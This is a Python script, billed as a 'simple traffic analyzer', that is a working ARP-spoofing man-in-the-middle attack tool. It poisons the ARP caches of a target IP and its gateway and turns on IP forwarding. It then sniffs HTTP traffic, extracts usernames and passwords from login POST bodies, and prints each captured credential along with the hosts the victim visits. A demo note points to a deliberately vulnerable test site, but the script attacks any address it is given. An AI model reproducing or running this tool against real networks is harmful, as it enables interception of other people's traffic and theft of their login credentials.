#!/usr/bin/env python3
"""
SIMPLE TRAFFIC ANALYZER - SHOWS ONLY URLs AND CREDENTIALS
"""

import scapy.all as scapy
import threading
import time
import re
import subprocess
import sys
import platform
from datetime import datetime
import urllib.parse
import os

class SimpleTrafficAnalyzer:
    def __init__(self):
        self.interface = None
        self.is_running = False
        self.http_credentials = []
        self.visited_sites = []
        self.system = platform.system().lower()
        
    def enable_ip_forwarding(self):
        if self.system == "linux":
            os.system("echo 1 > /proc/sys/net/ipv4/ip_forward 2>/dev/null")
        elif self.system == "darwin":  # macOS
            os.system("sysctl -w net.inet.ip.forwarding=1 2>/dev/null")
        
    def disable_ip_forwarding(self):
        if self.system == "linux":
            os.system("echo 0 > /proc/sys/net/ipv4/ip_forward 2>/dev/null")
        elif self.system == "darwin":  # macOS
            os.system("sysctl -w net.inet.ip.forwarding=0 2>/dev/null")
    
    def auto_detect_network(self):
        print("[+] Auto-detecting network...")
        
        try:
            if self.system == "linux" or self.system == "darwin":
                result = subprocess.run(['route', '-n', 'get', 'default'], 
                                      capture_output=True, text=True)
                if result.returncode == 0:
                    for line in result.stdout.split('\n'):
                        if 'interface:' in line:
                            self.interface = line.split(':')[1].strip()
                        elif 'gateway:' in line:
                            gateway_ip = line.split(':')[1].strip()
                
                if self.interface:
                    if self.system == "linux":
                        result = subprocess.run(['ip', 'addr', 'show', self.interface],
                                              capture_output=True, text=True)
                        ip_match = re.search(r'inet (\d+\.\d+\.\d+\.\d+)', result.stdout)
                    else:  # macOS
                        result = subprocess.run(['ifconfig', self.interface],
                                              capture_output=True, text=True)
                        ip_match = re.search(r'inet (\d+\.\d+\.\d+\.\d+)', result.stdout)
                    
                    if ip_match:
                        my_ip = ip_match.group(1)
                        print(f"[+] Detected: {self.interface}, IP: {my_ip}, Gateway: {gateway_ip}")
                        return self.interface, my_ip, gateway_ip
            
            interfaces = scapy.get_if_list()
            common_ifaces = ['en0', 'en1', 'wlan0', 'eth0']
            for iface in common_ifaces:
                if iface in interfaces:
                    self.interface = iface
                    break
            
            if not self.interface and interfaces:
                self.interface = interfaces[0]
            
            if self.interface:
                my_ip = scapy.get_if_addr(self.interface)
                gateway_ip = '192.168.1.1'
                
                try:
                    if self.system == "linux":
                        result = subprocess.run(['ip', 'route'], capture_output=True, text=True)
                        for line in result.stdout.split('\n'):
                            if 'default via' in line:
                                gateway_ip = line.split()[2]
                                break
                    elif self.system == "darwin":
                        result = subprocess.run(['netstat', '-rn'], capture_output=True, text=True)
                        for line in result.stdout.split('\n'):
                            if 'default' in line and self.interface in line:
                                gateway_ip = line.split()[1]
                                break
                except:
                    pass
                
                print(f"[+] Using: {self.interface}, IP: {my_ip}, Gateway: {gateway_ip}")
                return self.interface, my_ip, gateway_ip
                    
        except Exception as e:
            print(f"[-] Auto-detection failed: {e}")
        
        return None, None, None
    
    def extract_host_header(self, raw_data):
        try:
            host_match = re.search(rb'Host:\s*([^\r\n]+)', raw_data)
            if host_match:
                return host_match.group(1).decode('utf-8', errors='ignore')
        except:
            pass
        return None
    
    def extract_credentials(self, payload):
        credentials = {}
        
        patterns = {
            'username': [
                r'username=([^&]*)',
                r'user=([^&]*)', 
                r'email=([^&]*)',
                r'login=([^&]*)',
                r'uname=([^&]*)',
                r'u=([^&]*)'
            ],
            'password': [
                r'password=([^&]*)',
                r'pass=([^&]*)', 
                r'pwd=([^&]*)',
                r'pw=([^&]*)'
            ]
        }
        
        for field, regex_list in patterns.items():
            for regex in regex_list:
                matches = re.findall(regex, payload, re.IGNORECASE)
                if matches:
                    try:
                        decoded_value = urllib.parse.unquote(matches[0])
                        if decoded_value and len(decoded_value) > 0:
                            credentials[field] = decoded_value
                    except:
                        credentials[field] = matches[0]
                    break
        
        return credentials if credentials else None
    
    def process_packet(self, packet):
        try:
            if packet.haslayer(scapy.TCP) and packet.haslayer(scapy.Raw):
                raw_data = packet[scapy.Raw].load
                
                if packet.haslayer(scapy.IP):
                    src_ip = packet[scapy.IP].src
                else:
                    return
                
                dst_port = packet[scapy.TCP].dport
                timestamp = datetime.now().strftime("%H:%M:%S")
                
                # HTTP Traffic - Show URLs and credentials
                if dst_port == 80:
                    try:
                        decoded_data = raw_data.decode('utf-8', errors='ignore')
                        host = self.extract_host_header(raw_data) or "Unknown"
                        
                        # GET requests - show URLs
                        if b'GET' in raw_data:
                            path_match = re.search(r'GET\s+([^\s]+)', decoded_data)
                            path = path_match.group(1) if path_match else "/"
                            
                            # Only show interesting URLs (not images, css, js)
                            if not any(ext in path.lower() for ext in ['.jpg', '.png', '.css', '.js', '.ico', '.gif']):
                                if host not in self.visited_sites:
                                    self.visited_sites.append(host)
                                    print(f"[{timestamp}] 🌐 Website: {host}")
                                
                                # Show pages with forms
                                if any(keyword in path.lower() for keyword in ['login', 'signin', 'auth', 'register', 'password']):
                                    print(f"[{timestamp}] 🔍 Page: {host}{path}")
                        
                        # POST requests - capture credentials
                        elif b'POST' in raw_data:
                            path_match = re.search(r'POST\s+([^\s]+)', decoded_data)
                            path = path_match.group(1) if path_match else "/"
                            
                            # Extract POST body
                            body_match = decoded_data.split('\r\n\r\n')
                            if len(body_match) > 1:
                                body = body_match[1]
                                
                                # Look for credentials
                                credentials = self.extract_credentials(body)
                                if credentials:
                                    self.http_credentials.append({
                                        'timestamp': timestamp,
                                        'host': host,
                                        'path': path,
                                        'credentials': credentials,
                                        'source_ip': src_ip
                                    })
                                    
                                    print(f"\n[{timestamp}] 🔥 CREDENTIALS FOUND!")
                                    print(f"    Website: {host}{path}")
                                    print(f"    From: {src_ip}")
                                    
                                    for key, value in credentials.items():
                                        print(f"    {key.upper()}: {value}")
                                    print("    " + "="*50)
                                
                                # Show POST data even without clear credentials
                                elif len(body) > 10 and any(keyword in path.lower() for keyword in ['login', 'signin', 'auth']):
                                    print(f"[{timestamp}] 📨 Login attempt: {host}{path}")
                                    if len(body) < 100:
                                        print(f"    Data: {body}")
                    
                    except:
                        pass
                
                # HTTPS Traffic - Show domains only
                elif dst_port == 443:
                    host = self.extract_host_header(raw_data)
                    if host and host not in self.visited_sites:
                        self.visited_sites.append(host)
                        print(f"[{timestamp}] 🔒 HTTPS Site: {host}")
        
        except:
            pass
    
    def sniff_traffic(self):
        print(f"[+] Monitoring traffic on {self.interface}...")
        
        try:
            filter_str = "tcp port 80 or tcp port 443"
            scapy.sniff(
                iface=self.interface,
                filter=filter_str,
                prn=self.process_packet,
                store=0,
                stop_filter=lambda x: not self.is_running
            )
        except Exception as e:
            print(f"[-] Sniffing error: {e}")
    
    def get_mac(self, ip):
        try:
            arp_request = scapy.ARP(pdst=ip)
            broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
            arp_request_broadcast = broadcast / arp_request
            answered = scapy.srp(arp_request_broadcast, timeout=3, verbose=False)[0]
            return answered[0][1].hwsrc if answered else None
        except:
            return None
    
    def send_arp_response(self, target_ip, target_mac, spoof_ip):
        try:
            arp_response = scapy.Ether(dst=target_mac) / scapy.ARP(
                op=2, pdst=target_ip, hwdst=target_mac, 
                psrc=spoof_ip, hwsrc=scapy.get_if_hwaddr(self.interface)
            )
            scapy.sendp(arp_response, iface=self.interface, verbose=False)
        except:
            pass
    
    def start_arp_spoofing(self, target_ip):
        print(f"[+] ARP spoofing: {target_ip} <-> {self.gateway_ip}")
        
        def arp_spoof():
            while self.is_running:
                try:
                    target_mac = self.get_mac(target_ip)
                    gateway_mac = self.get_mac(self.gateway_ip)
                    
                    if target_mac and gateway_mac:
                        self.send_arp_response(target_ip, target_mac, self.gateway_ip)
                        self.send_arp_response(self.gateway_ip, gateway_mac, target_ip)
                    time.sleep(2)
                except:
                    time.sleep(2)
        
        threading.Thread(target=arp_spoof, daemon=True).start()
    
    def restore_arp(self, target_ip):
        print("[+] Restoring network...")
        try:
            target_mac = self.get_mac(target_ip)
            gateway_mac = self.get_mac(self.gateway_ip)
            
            if target_mac and gateway_mac:
                for _ in range(3):
                    restore_packet = scapy.Ether(dst=target_mac) / scapy.ARP(
                        op=2, pdst=target_ip, hwdst=target_mac, 
                        psrc=self.gateway_ip, hwsrc=gateway_mac
                    )
                    scapy.sendp(restore_packet, iface=self.interface, verbose=False)
                    
                    restore_packet = scapy.Ether(dst=gateway_mac) / scapy.ARP(
                        op=2, pdst=self.gateway_ip, hwdst=gateway_mac,
                        psrc=target_ip, hwsrc=target_mac
                    )
                    scapy.sendp(restore_packet, iface=self.interface, verbose=False)
                    time.sleep(0.5)
        except:
            pass
    
    def start_demonstration(self, target_ip, duration=300):
        print("="*60)
        print("SIMPLE TRAFFIC ANALYZER - URLs & CREDENTIALS ONLY")
        print("="*60)
        
        self.interface, self.my_ip, self.gateway_ip = self.auto_detect_network()
        
        if not self.interface:
            print("[-] Auto-detection failed!")
            return
        
        print(f"\n[+] Target: {target_ip}")
        print(f"[+] Gateway: {self.gateway_ip}")
        print(f"[+] Interface: {self.interface}")
        
        print("\n[+] Starting in 3 seconds...")
        time.sleep(3)
        
        self.is_running = True
        self.enable_ip_forwarding()
        
        try:
            self.start_arp_spoofing(target_ip)
            
            sniff_thread = threading.Thread(target=self.sniff_traffic, daemon=True)
            sniff_thread.start()
            
            print(f"\n[🎯] MONITORING - {duration} seconds")
            print("[📋] Target should visit: http://testphp.vulnweb.com/login.php")
            print("     Username: test, Password: test")
            print("\n[⏹️] Press Ctrl+C to stop\n")
            
            time.sleep(duration)
            
        except KeyboardInterrupt:
            print("\n[!] Stopping...")
        finally:
            self.stop_demonstration(target_ip)
    
    def stop_demonstration(self, target_ip):
        self.is_running = False
        time.sleep(1)
        self.restore_arp(target_ip)
        self.disable_ip_forwarding()
        
        print(f"\n[📊] Summary: {len(self.http_credentials)} credentials found")
        if self.http_credentials:
            for cred in self.http_credentials:
                print(f"    {cred['host']} - {cred['credentials']}")

def main():
    if os.geteuid() != 0 and platform.system().lower() != "windows":
        print("❌ Run with sudo: sudo python3 simple_analyzer.py [target_ip]")
        sys.exit(1)
    
    if len(sys.argv) < 2:
        print("Usage: sudo python3 simple_analyzer.py [target_ip]")
        print("Example: sudo python3 simple_analyzer.py 10.0.0.212")
        sys.exit(1)
    
    target_ip = sys.argv[1]
    duration = 300
    
    if len(sys.argv) > 2:
        try:
            duration = int(sys.argv[2])
        except:
            pass
    
    print(f"🚀 Simple Traffic Analyzer - Target: {target_ip}")
    
    analyzer = SimpleTrafficAnalyzer()
    analyzer.start_demonstration(target_ip, duration)

if __name__ == "__main__":
    main()
